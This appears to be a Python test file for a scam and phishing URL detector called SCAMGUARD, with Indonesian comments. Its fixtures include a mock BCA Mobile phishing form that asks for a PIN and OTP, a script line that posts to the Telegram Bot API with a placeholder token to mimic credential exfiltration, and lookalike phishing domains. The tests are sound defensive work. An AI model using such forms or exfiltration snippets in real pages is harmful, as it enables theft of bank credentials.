"""Smoke & Deep-Forensics test suite SCAMGUARD v2.5."""
from __future__ import annotations

import bert_model
import main


def _make_page(url: str, html: str) -> dict:
    base = main._empty_page(main.analyze_url(url), "")
    f = bert_model.analyze_html_forensics(html, url)
    base.update(f)
    base["accessible"] = True
    base["http_status"] = 200
    base["content_type"] = "text/html"
    return base


def run() -> None:
    h = main.health()
    tf = h["threat_feeds"]
    print(
        f"HEALTH v{h['version']}: url_ai={h['url_ai_loaded']} "
        f"(test_f1={h['url_ai'].get('test_macro_f1')}) | "
        f"feeds: judi={tf['gambling_blocklist_count']:,} phish={tf['phish_feed_count']:,} "
        f"malware={tf['malware_feed_count']:,} | llm={h['llm_enabled']}"
    )
    print("-" * 108)

    cases = [
        ("https://google.com", "lo", None),
        ("https://www.bca.co.id", "lo", None),
        ("https://polije.ac.id", "lo", None),
        ("https://github.com/openai/whisper", "lo", None),
        ("https://kompas.com/berita/terkini", "lo", None),
        ("http://login-update.com/verify", "hi", None),
        ("https://bca-verifikasi-tarif.xyz/login", "hi", None),
        ("https://dana-kaget-gratis.vercel.app/claim", "hi", None),
        ("https://paypa1-secure-check.top/account", "hi", None),
        ("https://888truecasino.com/free-slots", "gb", None),
        ("https://slotgacor88.xyz/daftar", "gb", None),
        ("https://0-bdmbet.com/", "gb", None),  # cocok di 342k blocklist judi
        ("https://undangan-pernikahan-resmi.my.id/undangan.apk", "hi", None),
        ("http://185.220.101.4/admin/login", "hi", None),
        ("https://bit.ly/abc123", "md", None),
        ("Halo kak selamat menang hadiah! Klik https://hadiah-bri-resmi.top/verif sekarang", "hi", None),
        # Zero-day phishing domain polos: menyamar BCA Mobile + minta OTP & PIN
        (
            "https://info-layanan-nasabah-2026.com/",
            "hi",
            _make_page(
                "https://info-layanan-nasabah-2026.com/",
                "<html><head><title>BCA Mobile - Konfirmasi Tarif Baru</title></head>"
                "<body><h1>Perubahan Tarif Transaksi BCA Mobile</h1>"
                "<form><input type='text' name='pin' placeholder='Masukkan PIN ATM'/>"
                "<input type='text' name='otp' placeholder='Kode OTP SMS'/></form></body></html>",
            ),
        ),
        # Zero-day phishing domain polos dengan skrip eksfiltrasi Telegram Bot API
        (
            "https://portal-berkas-digital.com/",
            "hi",
            _make_page(
                "https://portal-berkas-digital.com/",
                "<html><head><title>Portal Dokumen</title></head><body>"
                "<form><input type='password' name='pass'/></form>"
                "<script>fetch('https://api.telegram.org/bot123456789:AAFakeTokenExample1234567890/sendMessage');</script>"
                "</body></html>",
            ),
        ),
        # Artikel berita kompas tentang BCA (BUKAN phishing -> tidak boleh false positive)
        (
            "https://www.kompas.com/money/read/2026/05/01/bca-mobile-fitur-baru",
            "lo",
            _make_page(
                "https://www.kompas.com/money/read/2026/05/01/bca-mobile-fitur-baru",
                "<html><head><title>BCA Mobile Luncurkan Fitur Keamanan Baru - Kompas.com</title></head>"
                "<body><h1>BCA Mobile Luncurkan Fitur Baru</h1><p>Jakarta - Bank BCA meluncurkan pembaruan aplikasi.</p></body></html>",
            ),
        ),
        # Kasus nyata dari dosen: artikel JETE tentang store di Bandara (jgn salah tangkap "bandar" ⊂ "bandara"!)
        (
            "https://jete.id/blog/daftar-alamat-store-jete-bandara/",
            "lo",
            _make_page(
                "https://jete.id/blog/daftar-alamat-store-jete-bandara/",
                "<html><head><title>Daftar Alamat JETE Bandara - JETE October Deals</title></head>"
                "<body><h1>JETE Bandara Soekarno Hatta, Bandara Juanda, dan Bandara Sultan Hasanuddin</h1>"
                "<p>Kami membuka store baru di tiga bandara besar Indonesia dengan promo menarik dan poin belanja.</p></body></html>",
            ),
        ),
        # Kasus geografis "Bandar Lampung" & teknologi "slot memori" & berita blokir judi online
        ("https://www.bandarlampungkota.go.id/berita", "lo", None),
        (
            "https://reviewgadget.id/hp-dengan-slot-memori-eksternal",
            "lo",
            _make_page(
                "https://reviewgadget.id/hp-dengan-slot-memori-eksternal",
                "<html><head><title>Rekomendasi HP dengan Slot Memori Eksternal</title></head>"
                "<body><p>Daftar smartphone terbaru yang masih dilengkapi slot microSD dan dual SIM.</p></body></html>",
            ),
        ),
        (
            "https://www.kompas.com/tren/read/2026/05/komdigi-blokir-situs-judi-online",
            "lo",
            _make_page(
                "https://www.kompas.com/tren/read/2026/05/komdigi-blokir-situs-judi-online",
                "<html><head><title>Komdigi Blokir Ribuan Situs Judi Online</title></head>"
                "<body><p>Pemerintah terus memberantas perjudian daring demi melindungi masyarakat.</p></body></html>",
            ),
        ),
        # Aplikasi sah di Vercel (seperti SCAMGUARD sendiri / portofolio mahasiswa) -> tidak boleh false positive!
        (
            "https://scamguard-akpol.vercel.app/",
            "lo",
            _make_page(
                "https://scamguard-akpol.vercel.app/",
                "<html><head><title>SCAMGUARD - Deteksi Link Berbahaya</title></head>"
                "<body><h1>Cek Link Apa Pun, Hindari Ancaman</h1><p>Platform keamanan web oleh Tim Akpoll Politeknik Negeri Jember.</p></body></html>",
            ),
        ),
        (
            "https://mahasiswa-portofolio.vercel.app/",
            "lo",
            _make_page(
                "https://mahasiswa-portofolio.vercel.app/",
                "<html><head><title>Portofolio Mahasiswa TI</title></head>"
                "<body><h1>Halo, saya mahasiswa Teknik Informatika</h1><p>Daftar proyek web dan mobile.</p></body></html>",
            ),
        ),
    ]

    passed = 0
    for inp, expected, page in cases:
        r = main._build_check_result(inp, skip_live_fetch=True, use_llm=False, override_page=page)
        ok = r["level"] == expected or (expected == "hi" and r["level"] in ("hi", "gb"))
        passed += int(ok)
        mark = "OK  " if ok else "FAIL"
        print(f"[{mark}] {r['level']:>2} (exp {expected:>2}) | {r['score']:>3} | {r['threat_type']:<40} | {r['url'][:42]}")
    print("-" * 108)
    print(f"Hasil: {passed}/{len(cases)} lulus.")
    assert passed == len(cases), "Ada skenario uji yang belum sesuai ekspektasi!"


if __name__ == "__main__":
    run()
